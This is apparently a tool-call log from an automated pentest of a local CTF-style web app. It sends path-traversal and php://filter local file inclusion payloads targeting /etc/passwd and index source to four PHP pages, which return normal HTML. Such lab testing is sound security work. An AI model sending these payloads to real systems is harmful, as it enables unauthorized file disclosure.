# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: lfi_traversal_four_pages
- **Call ID**: 3KvAV0YGIQrDoC9ffLN4CqiPZeN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32884
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: |-
    /home.php
    /about.php
    /contact.php
    /login.php
query-params: file=../../../../etc/passwd&page=php://filter/convert.base64-encode/resource=index
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/4] /contact.php -> Status: 200, Size: 1202 bytes
[info] [1/4] /home.php -> Status: 200, Size: 5609 bytes
[info] [2/4] /about.php -> Status: 200, Size: 4442 bytes
[info] [4/4] /login.php -> Status: 200, Size: 1089 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2599551674.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /contact.php
Status: 200
Size: 1202 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 16:34:47 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1202

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
                <form action="contact.php" method="post">
            <label for="name">Name:</label>
            <input type="text" id="name" name="name" required>
            
            <label for="email">Email:</label>
            <input type="email" id="email" name="email" required>
            
            <label for="message">Message:</label>
            <textarea id="message" name="message" required></textarea>
            
            <input type="submit" value="Submit">
        </form>
            </div>
</body>
</html>



--- Request #1 ---
Path: /home.php
Status: 200
Size: 5609 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 16:34:47 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5609

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>XBOW App</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Welcome to XBOW</h1>
        <h2>Application Security for AI</h2>
        <p>
        An autonomous pentester powered by AI is transforming the cybersecurity landscape by automating complex tasks traditionally performed by human experts. This advanced system leverages machine learning algorithms and artificial intelligence to independently solve Capture The Flag (CTF) challenges, conduct thorough penetration testing, and discover bugs in bug bounty programs. The integration of AI in pentesting enhances efficiency, accuracy, and the scope of security assessments.

        AI-driven autonomous pentesters are designed to tackle CTF challenges, which are simulated environments created to test cybersecurity skills. These challenges often involve intricate problems that require deep knowledge of security vulnerabilities, exploitation techniques, and defensive strategies. By analyzing vast amounts of data and learning from previous attempts, an AI-powered pentester can quickly identify and exploit weaknesses within these environments. This capability not only helps in honing cybersecurity skills but also in identifying potential vulnerabilities that might exist in real-world systems.
    
... (truncated)

--- Request #2 ---
Path: /about.php
Status: 200
Size: 4442 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 16:34:47 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 4442

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>About</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
        <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>About This Website</h1>
        <p>
        Artificial Intelligence (AI) is revolutionizing the field of security by offering advanced tools and methodologies to safeguard sensitive information and critical infrastructures. The traditional methods of security, which often rely on manual monitoring and static rule-based systems, are increasingly inadequate in the face of evolving and sophisticated cyber threats. AI, with its ability to learn, adapt, and analyze vast amounts of data in real-time, provides a dynamic and robust approach to security.

        One of the primary advantages of AI in security is its capability for real-time threat detection. AI algorithms can sift through enormous datasets to identify unusual patterns and behaviors that may signify a security breach. Unlike human analysts, AI systems do not suffer from fatigue and can operate continuously, ensuring constant vigilance. This allows organizations to detect threats more quickly and respond more effectively, potentially mitigating damage before it occurs.
        <br/><br/>
        AI also excels in predictive analytics, which is critical for preempting security incidents. By analyzing historical data and identifying 
... (truncated)

--- Request #4 ---
Path: /login.php
Status: 200
Size: 1089 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 16:34:47 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1089

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Login</h1>
                <form action="login.php" method="post">
            <label for="username">Username:</label>
            <input type="text" id="username" name="username" required>
            
            <label for="password">Password:</label>
            <input type="password" id="password" name="password" required>
            
            <input type="submit" value="Login">
        </form>
            </div>
</body>
</html>




[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /contact.php                                       200      1202      
[info] 1      /home.php                                          200      5609      
[info] 2      /about.php                                         200      4442      
[info] 4      /login.php                                         200      1089      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
